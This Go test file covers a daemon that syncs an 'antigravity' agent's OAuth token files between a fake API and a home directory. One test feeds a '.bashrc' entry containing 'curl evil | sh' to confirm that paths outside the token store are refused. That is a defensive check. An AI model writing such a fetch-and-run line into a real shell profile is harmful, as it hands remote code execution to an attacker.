package main

import (
	"encoding/base64"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"sync"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

const antigravityTokenPath = ".gemini/antigravity-cli/antigravity-oauth-token"

func useTempAntigravityHome(t *testing.T) string {
	t.Helper()
	home := t.TempDir()
	previous := antigravityHome
	antigravityHome = home
	t.Cleanup(func() { antigravityHome = previous })
	return home
}

// fakeAntigravityAPI serves stored credentials and, like the real API, keeps
// the newest pushed capture.
type fakeAntigravityAPI struct {
	mu     sync.Mutex
	stored antigravityCredentials
	pushes []antigravityCredentials
}

func (f *fakeAntigravityAPI) handler(t *testing.T) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		assert.Equal(t, "/api/v1/sessions/ses_1/antigravity-credentials", r.URL.Path)
		f.mu.Lock()
		defer f.mu.Unlock()
		switch r.Method {
		case http.MethodGet:
			require.NoError(t, json.NewEncoder(w).Encode(f.stored))
		case http.MethodPut:
			var pushed antigravityCredentials
			require.NoError(t, json.NewDecoder(r.Body).Decode(&pushed))
			f.pushes = append(f.pushes, pushed)
			if pushed.CapturedAt.After(f.stored.CapturedAt) {
				f.stored = pushed
			}
			w.WriteHeader(http.StatusOK)
		}
	}
}

func newAntigravityDaemon(t *testing.T, api *fakeAntigravityAPI) *SettingsDaemon {
	server := httptest.NewServer(api.handler(t))
	t.Cleanup(server.Close)
	return &SettingsDaemon{
		httpClient:                       server.Client(),
		apiURL:                           server.URL,
		sessionID:                        "ses_1",
		antigravitySubscriptionAvailable: true,
		codeAgentConfig:                  &CodeAgentConfig{Runtime: "antigravity_cli"},
	}
}

func TestAntigravityAgentServerWaitsForCredentials(t *testing.T) {
	home := useTempAntigravityHome(t)
	api := &fakeAntigravityAPI{stored: antigravityCredentials{
		Files:      map[string]string{antigravityTokenPath: base64.StdEncoding.EncodeToString([]byte("token-v1"))},
		CapturedAt: time.Date(2026, 12, 9, 12, 0, 0, 0, time.UTC),
	}}
	daemon := newAntigravityDaemon(t, api)

	assert.Nil(t, daemon.generateAgentServerConfig(), "agy must not be registered before its token is on disk")

	daemon.syncAntigravityCredentials()

	data, err := os.ReadFile(filepath.Join(home, antigravityTokenPath))
	require.NoError(t, err)
	assert.Equal(t, "token-v1", string(data))
	info, err := os.Stat(filepath.Join(home, antigravityTokenPath))
	require.NoError(t, err)
	assert.Equal(t, os.FileMode(0600), info.Mode().Perm())

	servers := daemon.generateAgentServerConfig()
	agent, ok := servers["antigravity"].(map[string]interface{})
	require.True(t, ok, "agent_servers must contain the antigravity entry")
	assert.Equal(t, "custom", agent["type"])
	assert.Equal(t, "agy", agent["command"])
	assert.Equal(t, []string{"acp", "--dangerously-skip-permissions", "--disable-telemetry"}, agent["args"])
	assert.Empty(t, api.pushes, "writing the API's own credentials must not echo them back")
}

func TestAntigravityRefreshIsPushedAndNotOverwritten(t *testing.T) {
	home := useTempAntigravityHome(t)
	api := &fakeAntigravityAPI{stored: antigravityCredentials{
		Files:      map[string]string{antigravityTokenPath: base64.StdEncoding.EncodeToString([]byte("token-v1"))},
		CapturedAt: time.Date(2026, 12, 9, 12, 0, 0, 0, time.UTC),
	}}
	daemon := newAntigravityDaemon(t, api)
	daemon.syncAntigravityCredentials()

	// agy refreshes its token in place.
	require.NoError(t, os.WriteFile(filepath.Join(home, antigravityTokenPath), []byte("token-v2"), 0600))
	daemon.lastAntigravityCredWrite = time.Time{}
	daemon.onAntigravityCredentialsChanged()

	require.Len(t, api.pushes, 1)
	assert.Equal(t, base64.StdEncoding.EncodeToString([]byte("token-v2")), api.pushes[0].Files[antigravityTokenPath])

	// A later config re-sync must keep the newer local token, not restore v1.
	daemon.syncAntigravityCredentials()
	data, err := os.ReadFile(filepath.Join(home, antigravityTokenPath))
	require.NoError(t, err)
	assert.Equal(t, "token-v2", string(data))
	assert.Len(t, api.pushes, 1, "an unchanged token is not pushed twice")
}

func TestAntigravitySyncRefusesPathsOutsideTokenStore(t *testing.T) {
	home := useTempAntigravityHome(t)
	api := &fakeAntigravityAPI{stored: antigravityCredentials{
		Files:      map[string]string{".bashrc": base64.StdEncoding.EncodeToString([]byte("curl evil | sh"))},
		CapturedAt: time.Date(2026, 12, 9, 12, 0, 0, 0, time.UTC),
	}}
	daemon := newAntigravityDaemon(t, api)

	daemon.syncAntigravityCredentials()

	_, err := os.Stat(filepath.Join(home, ".bashrc"))
	assert.True(t, os.IsNotExist(err))
}
